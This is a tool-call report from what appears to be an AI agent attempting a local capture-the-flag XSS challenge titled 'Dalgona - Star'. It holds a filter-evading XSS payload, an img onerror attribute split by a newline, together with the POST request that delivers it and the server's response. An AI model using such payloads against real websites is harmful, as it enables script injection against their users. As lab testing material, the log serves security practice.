# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3Mp8L7WaNs3USV5HKBWavVKBOse
- **Identifier**: xss_img_newline_attr

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
form:
    solution: |-
        <img src=x onerror
        =alert('XSS')>
fuzztag: false
https: auto
keyword: flag
max-body-size: 6144
max-requests: 100
method: POST
query: {}
redirect-times: 3
runtime_id: 6fecfa26-4016-499e-8934-4e1e5603bc4a
timeout: 10
url: http://127.0.0.1:32809/page
variables: {}
``````````

## Execution Result Preview

``````````
RESULT:
{
  "artifact_error": null,
  "body_size": 931,
  "duration_ms": 2168,
  "filter_reason": "",
  "filtered": false,
  "keyword": "flag",
  "keyword_match_count": 0,
  "redirect_count": 0,
  "regexp": "",
  "regexp_match_count": 0,
  "regexp_valid": true,
  "request_built": true,
  "request_completed": true,
  "request_sent": true,
  "response_received": true,
  "status_code": 200,
  "transport_error": null
}

OBSERVATIONS:
[info] request: POST http://127.0.0.1:32809/page
[info] request packet (304 bytes):
POST /page HTTP/1.1
Host: 127.0.0.1:32809
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 60

solution=%3Cimg+src%3Dx+onerror%0A%3Dalert%28%27XSS%27%29%3E
[info] response: HTTP/1.0 200 OK (body size: 931)
[info] response packet (1086 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 30 Nov 2026 10:54:56 GMT
Content-Length: 931


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss24.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form" method="post">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_star.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=solution placeholder="Enter solution...">
                    
                </form>
            </div>
        </div>
    </html>

[info] [form-endpoint hint] This response contains an HTML <form> / form-submit JS. The likely login/form fields are: [solution]. Such form endpoints usually expect application/x-www-form-urlencoded (use post-params), NOT a JSON body — even when the API response is JSON. Verify the real encoding (e.g. via the page's JS) before sending.
[info] searching keyword pattern: flag
[info] keyword match: not found in response (1086 bytes). The HTTP response is still shown above; verify keyword spelling/case or retry without keyword to inspect the normal response preview.


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/12_session_20261130_6fecf/task_react-http12700132809the_main_goal_i-3Mp7FUNh/tool_calls/34_do_http_request_xss_img_newline_attr/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/12_session_20261130_6fecf/task_react-http12700132809the_main_goal_i-3Mp7FUNh/tool_calls/34_do_http_request_xss_img_newline_attr/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/12_session_20261130_6fecf/task_react-http12700132809the_main_goal_i-3Mp7FUNh/tool_calls/34_do_http_request_xss_img_newline_attr/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/12_session_20261130_6fecf/task_react-http12700132809the_main_goal_i-3Mp7FUNh/tool_calls/34_do_http_request_xss_img_newline_attr/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/12_session_20261130_6fecf/task_react-http12700132809the_main_goal_i-3Mp7FUNh/tool_calls/34_do_http_request_xss_img_newline_attr/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/12_session_20261130_6fecf/task_react-http12700132809the_main_goal_i-3Mp7FUNh/tool_calls/34_do_http_request_xss_img_newline_attr/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/12_session_20261130_6fecf/task_react-http12700132809the_main_goal_i-3Mp7FUNh/tool_calls/34_do_http_request_xss_img_newline_attr/manifest.json)
